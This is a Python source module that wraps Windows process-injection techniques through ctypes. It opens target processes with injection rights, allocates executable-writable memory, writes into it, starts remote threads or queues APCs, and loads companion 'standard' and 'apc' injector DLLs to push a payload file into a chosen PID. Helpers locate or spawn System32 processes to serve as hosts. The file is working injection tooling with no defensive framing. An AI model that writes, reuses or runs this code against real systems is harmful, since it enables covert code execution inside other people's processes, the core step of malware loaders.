import ctypes
import os
import sys
import time
from pathlib import Path
from typing import Optional, List, Tuple, Any, Dict


DLL_DIR = Path(__file__).parent.parent / "cpp"
STANDARD_DLL = DLL_DIR / "standard_injector.dll"
APC_DLL = DLL_DIR / "apc_injector.dll"


class WindowsAPIError(Exception):
    pass


def is_windows() -> bool:
    return sys.platform == 'win32' or sys.platform.startswith('cygwin')


def load_injection_dll(technique: str) -> Optional[ctypes.CDLL]:
    if not is_windows():
        return None
        
    dll_path = None
    if technique.lower() == "standard":
        dll_path = STANDARD_DLL
    elif technique.lower() == "apc":
        dll_path = APC_DLL
        
    if dll_path and dll_path.exists():
        try:
            return ctypes.CDLL(str(dll_path))
        except Exception as e:
            raise WindowsAPIError(f"Failed to load DLL {dll_path}: {e}")
    return None


def open_process_with_access(pid: int, access_flags: int) -> int:
    if not is_windows():
        return 0
        
    try:
        handle = ctypes.windll.kernel32.OpenProcess(access_flags, False, pid)
        if not handle:
            raise WindowsAPIError(f"OpenProcess failed for PID {pid}")
        return handle
    except Exception as e:
        raise WindowsAPIError(f"OpenProcess error: {e}")


PROCESS_ALL_ACCESS = 0x1F0FFF
PROCESS_CREATE_THREAD = 0x0002
PROCESS_VM_OPERATION = 0x0008
PROCESS_VM_READ = 0x0010
PROCESS_VM_WRITE = 0x0020
PROCESS_QUERY_INFORMATION = 0x0400

STANDARD_ACCESS = PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_QUERY_INFORMATION


def virtual_alloc_ex(process_handle: int, size: int) -> int:
    if not is_windows():
        return 0
        
    addr = ctypes.windll.kernel32.VirtualAllocEx(
        process_handle, None, size, 0x1000, 0x40
    )
    if not addr:
        raise WindowsAPIError("VirtualAllocEx failed")
    return addr


def write_process_memory(process_handle: int, address: int, data: bytes) -> bool:
    if not is_windows():
        return False
        
    bytes_written = ctypes.c_size_t()
    result = ctypes.windll.kernel32.WriteProcessMemory(
        process_handle, address, data, len(data), ctypes.byref(bytes_written)
    )
    return bool(result) and bytes_written.value == len(data)


def read_process_memory(process_handle: int, address: int, size: int) -> Optional[bytes]:
    if not is_windows():
        return None
        
    buffer = ctypes.create_string_buffer(size)
    bytes_read = ctypes.c_size_t()
    result = ctypes.windll.kernel32.ReadProcessMemory(
        process_handle, address, buffer, size, ctypes.byref(bytes_read)
    )
    if result:
        return buffer.raw[:bytes_read.value]
    return None


def create_remote_thread(process_handle: int, start_address: int, param: int = 0) -> int:
    if not is_windows():
        return 0
        
    thread_handle = ctypes.windll.kernel32.CreateRemoteThread(
        process_handle, None, 0, start_address, param, 0, None
    )
    if not thread_handle:
        raise WindowsAPIError("CreateRemoteThread failed")
    return thread_handle


def queue_user_apc(thread_handle: int, apc_routine: int, param: int = 0) -> bool:
    if not is_windows():
        return False
        
    result = ctypes.windll.kernel32.QueueUserAPC(
        apc_routine, thread_handle, param
    )
    return bool(result)


def resume_thread(thread_handle: int) -> int:
    if not is_windows():
        return 0
    return ctypes.windll.kernel32.ResumeThread(thread_handle)


def enumerate_threads(process_id: int) -> List[int]:
    threads = []
    if not is_windows():
        return threads
        
    TH32CS_SNAPTHREAD = 0x00000004
    TH32CS_SNAPMODULE = 0x00000008
    
    class THREADENTRY32(ctypes.Structure):
        _fields_ = [
            ("dwSize", ctypes.c_uint32),
            ("cntUsage", ctypes.c_uint32),
            ("th32ThreadID", ctypes.c_uint32),
            ("th32OwnerProcessID", ctypes.c_uint32),
            ("tpBasePri", ctypes.c_int32),
            ("dwFlags", ctypes.c_uint32),
        ]
    
    snapshot = ctypes.windll.kernel32.CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0)
    if snapshot:
        entry = THREADENTRY32()
        entry.dwSize = ctypes.sizeof(THREADENTRY32)
        
        if ctypes.windll.kernel32.Thread32First(snapshot, ctypes.byref(entry)):
            while True:
                if entry.th32OwnerProcessID == process_id:
                    threads.append(entry.th32ThreadID)
                if not ctypes.windll.kernel32.Thread32Next(snapshot, ctypes.byref(entry)):
                    break
                    
        ctypes.windll.kernel32.CloseHandle(snapshot)
        
    return threads


def open_thread(thread_id: int, access_flags: int = 0x1F03FF) -> int:
    if not is_windows():
        return 0
        
    handle = ctypes.windll.kernel32.OpenThread(access_flags, False, thread_id)
    return handle if handle else 0


def close_handle(handle: int) -> bool:
    if not is_windows():
        return False
    return bool(ctypes.windll.kernel32.CloseHandle(handle))


def get_last_error() -> int:
    if not is_windows():
        return 0
    return ctypes.windll.kernel32.GetLastError()


def format_last_error() -> str:
    if not is_windows():
        return "Not on Windows"
        
    FORMAT_MESSAGE_FROM_SYSTEM = 0x00001000
    FORMAT_MESSAGE_IGNORE_INSERTS = 0x00000200
    
    buffer = ctypes.create_string_buffer(256)
    ctypes.windll.kernel32.FormatMessageW(
        FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS,
        None,
        get_last_error(),
        0,
        buffer,
        256,
        None
    )
    return buffer.value.decode('utf-16').rstrip('\r\n')


def get_module_handle(module_name: Optional[str] = None) -> int:
    if not is_windows():
        return 0
        
    if module_name:
        return ctypes.windll.kernel32.GetModuleHandleW(module_name)
    return ctypes.windll.kernel32.GetModuleHandleW(None)


def get_proc_address(module_handle: int, function_name: str) -> int:
    if not is_windows():
        return 0
    return ctypes.windll.kernel32.GetProcAddress(module_handle, function_name.encode('ascii'))


def inject_via_std_dll(pid: int, payload_path: str) -> bool:
    dll = load_injection_dll("standard")
    if not dll:
        return False
        
    try:
        dll.inject_standard.argtypes = [ctypes.c_int, ctypes.c_char_p]
        dll.inject_standard.restype = ctypes.c_bool
        return dll.inject_standard(pid, payload_path.encode('utf-8'))
    except Exception:
        return False


def inject_via_apc_dll(pid: int, payload_path: str) -> bool:
    dll = load_injection_dll("apc")
    if not dll:
        return False
        
    try:
        dll.inject_apc.argtypes = [ctypes.c_int, ctypes.c_char_p]
        dll.inject_apc.restype = ctypes.c_bool
        return dll.inject_apc(pid, payload_path.encode('utf-8'))
    except Exception:
        return False


def find_process_pid(process_name: str) -> Optional[int]:
    if not is_windows():
        return None
        
    import subprocess
    try:
        result = subprocess.run(
            ['tasklist', '/FI', f'IMAGENAME eq {process_name}', '/NH'],
            capture_output=True, text=True
        )
        for line in result.stdout.split('\n'):
            if process_name.lower() in line.lower():
                parts = line.split()
                if len(parts) >= 2:
                    return int(parts[1])
    except Exception:
        pass
    return None


def spawn_process(process_name: str) -> Optional[int]:
    if not is_windows():
        return None
        
    try:
        startup_info = ctypes.Structure
        class STARTUPINFO(ctypes.Structure):
            _fields_ = [
                ("cb", ctypes.c_uint32),
                ("lpReserved", ctypes.c_void_p),
                ("lpDesktop", ctypes.c_void_p),
                ("lpTitle", ctypes.c_void_p),
                ("dwX", ctypes.c_uint32),
                ("dwY", ctypes.c_uint32),
                ("dwXSize", ctypes.c_uint32),
                ("dwYSize", ctypes.c_uint32),
                ("dwXCountChars", ctypes.c_uint32),
                ("dwYCountChars", ctypes.c_uint32),
                ("dwFillAttribute", ctypes.c_uint32),
                ("dwFlags", ctypes.c_uint32),
                ("wShowWindow", ctypes.c_uint16),
                ("cbReserved2", ctypes.c_uint16),
                ("lpReserved2", ctypes.c_void_p),
                ("hStdInput", ctypes.c_void_p),
                ("hStdOutput", ctypes.c_void_p),
                ("hStdError", ctypes.c_void_p),
            ]
            
        class PROCESS_INFORMATION(ctypes.Structure):
            _fields_ = [
                ("hProcess", ctypes.c_void_p),
                ("hThread", ctypes.c_void_p),
                ("dwProcessId", ctypes.c_uint32),
                ("dwThreadId", ctypes.c_uint32),
            ]
        
        si = STARTUPINFO()
        si.cb = ctypes.sizeof(STARTUPINFO)
        pi = PROCESS_INFORMATION()
        
        process_path = f"C:\\Windows\\System32\\{process_name}"
        
        result = ctypes.windll.kernel32.CreateProcessW(
            process_path,
            None,
            None,
            None,
            False,
            0,
            None,
            None,
            ctypes.byref(si),
            ctypes.byref(pi)
        )
        
        if result:
            ctypes.windll.kernel32.CloseHandle(pi.hThread)
            return pi.dwProcessId
    except Exception:
        pass
    return None


class ProcessHandle:
    def __init__(self, pid: int, access_flags: int = STANDARD_ACCESS):
        self.pid = pid
        self.handle = open_process_with_access(pid, access_flags)
        self._closed = False
        
    def __enter__(self):
        return self
        
    def __exit__(self, exc_type, exc_val, exc_tb):
        if not self._closed:
            self.close()
        return False
        
    def is_valid(self) -> bool:
        return self.handle != 0 and self.handle is not None and not self._closed
        
    def alloc(self, size: int) -> int:
        return virtual_alloc_ex(self.handle, size)
        
    def write(self, address: int, data: bytes) -> bool:
        return write_process_memory(self.handle, address, data)
        
    def read(self, address: int, size: int) -> Optional[bytes]:
        return read_process_memory(self.handle, address, size)
        
    def create_thread(self, start_address: int, param: int = 0) -> int:
        return create_remote_thread(self.handle, start_address, param)
        
    def close(self):
        if self.handle and not self._closed:
            try:
                close_handle(self.handle)
            except Exception:
                pass
            self._closed = True
            self.handle = 0
